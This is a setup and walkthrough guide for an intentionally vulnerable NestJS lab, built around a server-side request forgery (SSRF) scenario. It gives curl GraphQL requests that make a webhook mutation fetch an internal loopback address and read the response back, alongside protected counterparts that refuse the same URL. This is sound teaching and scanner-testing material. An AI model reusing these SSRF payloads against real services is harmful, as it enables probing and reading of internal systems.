# Demonstrating vulnerabilities with Postman

One place for the hands-on loop: start the lab, load the API collections, run them, and drive a single **vulnerable operation beside its protected counterpart** from end to end. Everything here uses loopback addresses, fake tokens and the harmless markers `42` and `zazzles-lab-marker`. For the full command reference — install, every test command, why the relays exist — see [setup-and-testing.md](setup-and-testing.md); for the topology this rides on, [architecture.md](architecture.md#the-shape-of-it); for the cross-service exploit path, [vulnerabilities/attack-paths.md](vulnerabilities/attack-paths.md).

## Contents

- [What you need](#what-you-need)
- [1. Start the lab](#1-start-the-lab)
- [2. Confirm it answers](#2-confirm-it-answers)
- [3. Import the environment and the collections](#3-import-the-environment-and-the-collections)
- [4. Run the collections under Newman](#4-run-the-collections-under-newman)
- [5. Drive one vulnerable operation and its counterpart](#5-drive-one-vulnerable-operation-and-its-counterpart)
- [6. Markers and safety](#6-markers-and-safety)
- [Where to go next](#where-to-go-next)

## What you need

Node and pnpm, and the repository installed and built, exactly as [setup-and-testing.md §1–2](setup-and-testing.md#1-what-you-need) describes. The two HTTP/2 services, `accounts` and `trading`, speak cleartext HTTP/2, which Postman, Newman, curl and Burp cannot send; the launcher puts an HTTP/1.1 **relay** in front of each so those tools can reach them unchanged ([setup-and-testing.md §4](setup-and-testing.md#4-why-there-are-relays)).

## 1. Start the lab

```bash
pnpm start
```

The command starts the three backend services, their in-memory databases and the two relays, then the gateway, and prints every address. The run below used a moved port set; on the default ports the addresses are gateway `3000`, `accounts` `3101`, `trading` `3102`, `notifications` `3103`, and the relays `3201` and `3202` (see [setup-and-testing.md §8](setup-and-testing.md#8-moving-the-lab-to-other-ports)).

```text
accounts: a relay on 127.0.0.1:4611, speaking HTTP/1.1
trading: a relay on 127.0.0.1:4612, speaking HTTP/1.1
accounts: starting on 127.0.0.1:4601
trading: starting on 127.0.0.1:4602
notifications: starting on 127.0.0.1:4603
gateway: starting on 127.0.0.1:4600
  GraphQL   POST http://127.0.0.1:4600/graphql
  Health    GET  http://127.0.0.1:4600/api/v1/health
  Reset     POST http://127.0.0.1:4600/api/v1/lab/reset
  Relay     accounts: HTTP/1.1 on http://127.0.0.1:4611, carried to the service over HTTP/2
  Relay     trading: HTTP/1.1 on http://127.0.0.1:4612, carried to the service over HTTP/2
```

The lab stays up until you stop it with Ctrl-C, which stops every process and database. `POST /api/v1/lab/reset` reloads the fake data at any time without a restart.

## 2. Confirm it answers

A few calls that need no token, run against the lab above (substitute the default ports):

```console
$ curl -s http://127.0.0.1:4600/api/v1/health
{"status":"ok","services":{"accounts":{"status":"ok","service":"accounts","store":{"engine":"mongodb","connected":true}},"trading":{"status":"ok","service":"trading","store":{"engine":"mysql","connected":true}},"notifications":{"status":"ok","service":"notifications","store":{"engine":"sqlite","connected":true}}}}

$ curl -s http://127.0.0.1:4600/graphql -H 'content-type: application/json' \
    -d '{"query":"{ __schema { queryType { name } } }"}'
{"data":{"__schema":{"queryType":{"name":"Query"}}}}
```

The gateway reports all three stores connected, and GraphQL introspection answers with no token — open on purpose (scenario [GQL-001](vulnerabilities/gql/README.md)). The relays carry a backend service's own health route through:

```console
$ curl -s http://127.0.0.1:4611/internal/health   # accounts, through its relay
{"status":"ok","service":"accounts","store":{"engine":"mongodb","connected":true}}
```

The same request sent straight at the `accounts` HTTP/2 listener over HTTP/1.1 fails (`curl` exits 1) — that is why the relay exists, not a fault.

## 3. Import the environment and the collections

In Postman, import `postman/local.postman_environment.json` and the four collections, one per service:

| File | Calls |
| --- | --- |
| `postman/gateway/vuln-nestjs.gateway.postman_collection.json` | the gateway (`{{gatewayUrl}}`) |
| `postman/accounts/vuln-nestjs.accounts.postman_collection.json` | `accounts` through its relay (`{{accountsUrl}}`) |
| `postman/trading/vuln-nestjs.trading.postman_collection.json` | `trading` through its relay (`{{tradingUrl}}`) |
| `postman/notifications/vuln-nestjs.notifications.postman_collection.json` | `notifications` directly (`{{notificationsUrl}}`) |

The environment gives the addresses — `accountsUrl` and `tradingUrl` already point at the relays — and four token variables, `accessToken` (Alice), `adminToken`, `bobToken` and `internalToken` (the service token). They ship **empty**: each run of the lab signs its own tokens with a secret made fresh at start and printed nowhere, so no usable token is committed. Fill them with a session of your own from the sign-in requests in the `accounts` collection, or run the whole set under Newman, which injects the run's tokens for you (next section).

## 4. Run the collections under Newman

One command runs all four collections under Newman against a fresh lab, with that run's addresses and tokens, and stops it again:

```bash
pnpm test:api
```

It sends **every request the four collections hold — 152 when this was counted, on 2026-12-01** — and exits `0` when each goes through and every assertion in the collections holds ([setup-and-testing.md §6](setup-and-testing.md#6-run-the-tests)). This is the drift-free way to exercise every scenario's request: the same collection files Postman imports, read by Newman. To run one collection on its own against a lab you already started, point Newman at that file with the environment; the single-request example in [setup-and-testing.md §6, "Under Newman"](setup-and-testing.md#under-newman) shows the shape and the token variables a run supplies.

## 5. Drive one vulnerable operation and its counterpart

The point of the lab is the pair: a vulnerable operation and a protected counterpart that takes the **identical** input and keeps it inert. [SSRF-001](vulnerabilities/ssrf.md#ssrf-001) is a clear one — and it crosses services, so it is also the worked example in [attack-paths.md](vulnerabilities/attack-paths.md). The run below is from 2026-12-01, on the port set of the sections above (on the default ports the gateway is `3000` and `trading`'s relay `3202`), with a session of Alice's in `$A` and one of the administrator's in `$B`, each taken as section 3 describes.

**The vulnerable operation** — `testWebhook(url)` on `notifications` POSTs to any URL with no guard, so a caller can make the service reach an address inside the lab and read the answer back. In the notifications collection it is the request **`SSRF-001: a webhook posted inside the lab`**, with **`SSRF-001: the internal answer read back from the record`** reading the response. Here the URL is `trading`'s relay, an internal address no allowlist names, and the mutation goes to the gateway, which relays it to `notifications`:

```console
$ curl -s http://127.0.0.1:4600/graphql -H 'content-type: application/json' -H "authorization: Bearer $A" -d '{"query":"mutation($url: String!) { testWebhook(url: $url) { url status attempts lastError } }","variables":{"url":"http://127.0.0.1:4612/internal/health"}}'
{"data":{"testWebhook":{"url":"http://127.0.0.1:4612/internal/health","status":"FAILED","attempts":1,"lastError":"the receiver answered 404"}}}

$ curl -s http://127.0.0.1:4600/api/v1/deliveries -H "authorization: Bearer $A"
[{"id":1,"alertId":null,"userId":"u-alice","url":"http://127.0.0.1:4612/internal/health","status":"FAILED","attempts":1,"lastError":"the receiver answered 404","responseBody":"{\"message\":\"Cannot POST /internal/health\",\"error\":\"Not Found\",\"statusCode\":404}","createdAt":"2026-12-01T23:19:33.000Z","deliveredAt":null}]
```

`notifications` posted to `trading`, a service it does not know, from inside the machine — and `trading`'s own answer came back to the caller in the delivery record. The route answers `GET` only, so the answer is its `404`: the gain is that an internal endpoint was addressed at all and its answer read. Pointed at a one-line stand-in listener instead of a real sibling, the same mutation comes back `DELIVERED` with the listener's body, which carries the marker `zazzles-lab-marker`: that reproduction, against the service alone, is in [ssrf.md § exploit lab](vulnerabilities/ssrf.md#ssrf-001-exploit) (run 2026-11-27). In Postman the request named above sends the same mutation; in Burp, send it to the gateway's `/graphql` from Repeater.

**The counterpart** — `setWebhookUrl(url)` takes the same URL and runs the outbound guard **before** any connection. The same call with `setWebhookUrl` in place of `testWebhook`, then the caller's stored webhook read back:

```console
$ curl -s http://127.0.0.1:4600/graphql -H 'content-type: application/json' -H "authorization: Bearer $A" -d '{"query":"mutation($url: String!) { setWebhookUrl(url: $url) { webhookUrl } }","variables":{"url":"http://127.0.0.1:4612/internal/health"}}'
{"errors":[{"message":"refused: the origin http://127.0.0.1:4612 is not on the webhook allowlist","path":["setWebhookUrl"],"extensions":{"code":"BAD_USER_INPUT","stacktrace":["… the stack trace every error of the lab carries, elided here (GQL-004) …"]}}]}

$ curl -s http://127.0.0.1:4600/graphql -H 'content-type: application/json' -H "authorization: Bearer $A" -d '{"query":"{ me { webhookUrl } }"}'
{"data":{"me":{"webhookUrl":"http://127.0.0.1:4010/webhook/alice"}}}
```

**The second counterpart** — `registerWebhook(url)` saves the string as given; the guard refuses it when a delivery is made, here by the administrator's `evaluateAlerts`:

```console
$ curl -s http://127.0.0.1:4600/graphql -H 'content-type: application/json' -H "authorization: Bearer $A" -d '{"query":"mutation($url: String!) { registerWebhook(url: $url) { webhookUrl } }","variables":{"url":"http://127.0.0.1:4612/internal/health"}}'
{"data":{"registerWebhook":{"webhookUrl":"http://127.0.0.1:4612/internal/health"}}}

$ curl -s http://127.0.0.1:4600/graphql -H 'content-type: application/json' -H "authorization: Bearer $B" -d '{"query":"mutation($prices: [PriceInput!]!) { evaluateAlerts(prices: $prices) { url status lastError } }","variables":{"prices":[{"symbol":"BTC-USD","price":"71000.00"}]}}'
{"data":{"evaluateAlerts":[{"url":"http://127.0.0.1:4612/internal/health","status":"FAILED","lastError":"refused: the origin http://127.0.0.1:4612 is not on the webhook allowlist"}]}}
```

Same URL, opposite outcome: where `testWebhook` reached `trading`, `setWebhookUrl` answered `BAD_USER_INPUT` and left Alice's webhook at its seeded value, and the delivery of `registerWebhook`'s URL was refused before any request left the service. **Scoped claim:** the counterpart defeats this flaw for this URL because the allowlist comparison happens before any socket opens — not a claim that every allowed origin is safe to fetch. The counterpart is what a scanner must leave alone; a CWE-918 report against it is a false positive. The full table is in [ssrf.md § vulnerable and protected](vulnerabilities/ssrf.md#ssrf-001-safe).

The same pattern drives every scenario: find its request in the service's collection by the scenario ID, send it, and read the per-scenario write-up under [vulnerabilities/](vulnerabilities/index.md) for the counterpart and why it holds.

## 6. Markers and safety

Every exploit here is inert. Addresses are loopback only; tokens and data are fake and reloaded by a reset; the values that prove an exploit landed are the harmless markers `42` and `zazzles-lab-marker`, never real secrets or files. Nothing is sent off the machine, and nothing persists past a stop.

## Where to go next

- The full command reference and the relays explained: [setup-and-testing.md](setup-and-testing.md).
- The weaknesses by family, each with its Postman request: [vulnerabilities/index.md](vulnerabilities/index.md).
- The cross-service exploit path, with sequence diagrams: [vulnerabilities/attack-paths.md](vulnerabilities/attack-paths.md).
